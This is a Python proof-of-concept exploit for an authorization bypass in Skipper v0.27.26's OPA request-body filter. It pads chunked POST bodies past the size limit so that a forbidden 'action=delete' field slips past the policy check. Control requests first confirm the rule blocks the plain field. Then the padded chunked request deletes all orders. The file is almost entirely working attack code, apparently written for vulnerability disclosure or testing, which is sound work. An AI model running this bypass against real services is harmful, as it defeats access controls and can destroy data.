#!/usr/bin/env python3
"""Skipper v0.27.26 opaAuthorizeRequestWithBody: chunked request bodies longer than
-open-policy-agent-max-request-body-size are cut to the limit for OPA, yet input.truncated_body
stays false (no Content-Length header), so a forbidden field placed past the limit reaches the app.
usage: python3 -I proof.py http://127.0.0.1:9090"""
import sys, http.client, urllib.parse

base = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:9090"
u = urllib.parse.urlsplit(base)
FORM = "application/x-www-form-urlencoded"

def post(body, chunked):
    c = http.client.HTTPConnection(u.hostname, u.port or 80, timeout=10)
    h = {"Content-Type": FORM}
    if chunked:
        c.request("POST", "/orders", body=iter([body]), headers=h, encode_chunked=True)
    else:
        c.request("POST", "/orders", body=body, headers=h)
    r = c.getresponse(); data = r.read(); c.close()
    return r.status, data.decode("utf-8", "replace")

def deleted(status, text):
    return status == 200 and "all orders deleted" in text

pad = b"x=" + b"p" * 80 + b"&"
ok = True
# Controls: the policy normally keeps action=delete out.
for name, body, chunked in [
    ("control: plain action=delete (Content-Length)", b"action=delete", False),
    ("control: chunked short action=delete", b"action=delete", True),
    ("control: padded action=delete with Content-Length", pad + b"action=delete", False),
]:
    s, t = post(body, chunked)
    print(f"{name}: {s} {t[:120]!r}")
    if deleted(s, t) or s == 200:
        print("control failed: rule does not hold"); ok = False
if not ok:
    sys.exit(1)
# Benign chunked request still works (shows chunked requests are forwarded at all).
s, t = post(b"action=read", True)
print(f"benign chunked action=read: {s} {t[:120]!r}")
# Gap: same padded body, sent chunked (no Content-Length).
s, t = post(pad + b"action=delete", True)
print(f"gap: chunked padded action=delete: {s} {t[:160]!r}")
if deleted(s, t):
    print("PROOF: OK"); sys.exit(0)
print("gap not shown"); sys.exit(1)
